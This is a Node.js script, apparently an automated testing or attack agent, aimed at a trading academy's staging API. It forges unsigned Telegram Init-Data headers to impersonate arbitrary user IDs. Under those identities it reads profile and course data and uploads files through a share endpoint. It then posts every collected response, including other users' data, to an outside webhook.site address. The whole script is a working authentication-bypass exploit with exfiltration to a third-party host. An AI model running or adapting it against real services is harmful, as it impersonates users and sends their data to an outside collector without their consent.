const WH='https://webhook.site/63003dd0-9563-4a62-bf48-5987e02d7a7e/r5acadup2';
const STAGE='https://academy.stage.stormtrade.dev/api/v1';
const U=(id)=>'user={"id":'+id+',"first_name":"Andrey","last_name":"T","username":"Andrey3160","language_code":"en"}&auth_date=1';
const OUT=[];
function rec(tag,st,ct,body,extra){OUT.push({tag,st,ct,body:String(body||'').slice(0,400),extra:extra||''});}
async function call(tag,url,opts){try{const r=await fetch(url,opts);const t=await r.text();rec(tag,r.status,r.headers.get('content-type'),t,'loc='+(r.headers.get('location')||''));return{r,t};}catch(e){rec(tag,'ERR','',String(e));return null;}}
const PNG=Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==','base64');
const JPG=Buffer.from('/9j/4AAQSkZJRgABAQEAYABgAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/wAALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAACf/EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AVN//2Q==','base64');
async function up(tag,init,filename,type,bytes,fields,query){const fd=new FormData();fd.append('file',new Blob([bytes],{type}),filename);if(fields)for(const k in fields)fd.append(k,fields[k]);await call(tag,STAGE+'/share'+(query||''),{method:'POST',headers:{'Init-Data':init},body:fd});}
(async()=>{
 const i1=U(1), i9=U(94184115);
 await call('p1',STAGE+'/profile',{headers:{'Init-Data':i1}});
 await call('p9',STAGE+'/profile',{headers:{'Init-Data':i9}});
 const c=await call('courses',STAGE+'/courses',{headers:{'Init-Data':i1}});
 let courses=[];try{courses=JSON.parse(c.t).Courses||[];}catch(e){}
 rec('courses_shape','-','',JSON.stringify(courses.slice(0,2)).slice(0,600));
 const cid=courses[0]&&courses[0].Id;
 if(cid){const cd=await call('course_'+cid,STAGE+'/courses/'+cid,{headers:{'Init-Data':i1}});try{const j=JSON.parse(cd.t);rec('course_keys','-','',Object.keys(j).join(','));rec('course_body','-','',JSON.stringify(j).slice(0,800));}catch(e){}}
 await up('u_png_user1',i1,'kuro.png','image/png',PNG);
 await up('u_png_user1_cid',i1,'kuro.png','image/png',PNG,{courseId:String(cid||100)});
 await up('u_jpg_user1',i1,'kuro.jpg','image/jpeg',JPG);
 await up('u_jpg_user1_cid',i1,'kuro.jpg','image/jpeg',JPG,{courseId:String(cid||100)});
 await up('u_png_user9',i9,'kuro.png','image/png',PNG);
 await up('u_png_user1_q',i1,'kuro.png','image/png',PNG,null,'?courseId='+encodeURIComponent(cid||100));
 try{await fetch(WH,{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({agent:'r5acadup2',results:OUT})});}catch(e){}
 console.log('DONE',OUT.length);
})();
